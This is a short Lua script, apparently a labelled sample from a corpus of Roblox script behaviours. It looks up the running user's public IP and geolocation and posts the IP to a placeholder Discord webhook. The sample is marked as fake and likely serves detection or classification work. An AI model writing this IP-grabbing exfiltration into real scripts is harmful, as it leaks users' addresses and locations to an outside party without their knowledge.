-- Surface (HTTP, ip_grab): looks up the public IP and geolocation, then posts it to a fake webhook.
local ip = game:HttpGet("https://api.ipify.org")
local geo = game:HttpGet("http://ip-api.com/json/" .. ip)
request({
	Url = "https://discord.com/api/webhooks/000000000000000000/rove-corpus-fake-ip",
	Method = "POST",
	Headers = {["Content-Type"] = "application/json"},
	Body = '{"content":"' .. ip .. ' ' .. #geo .. '"}',
})
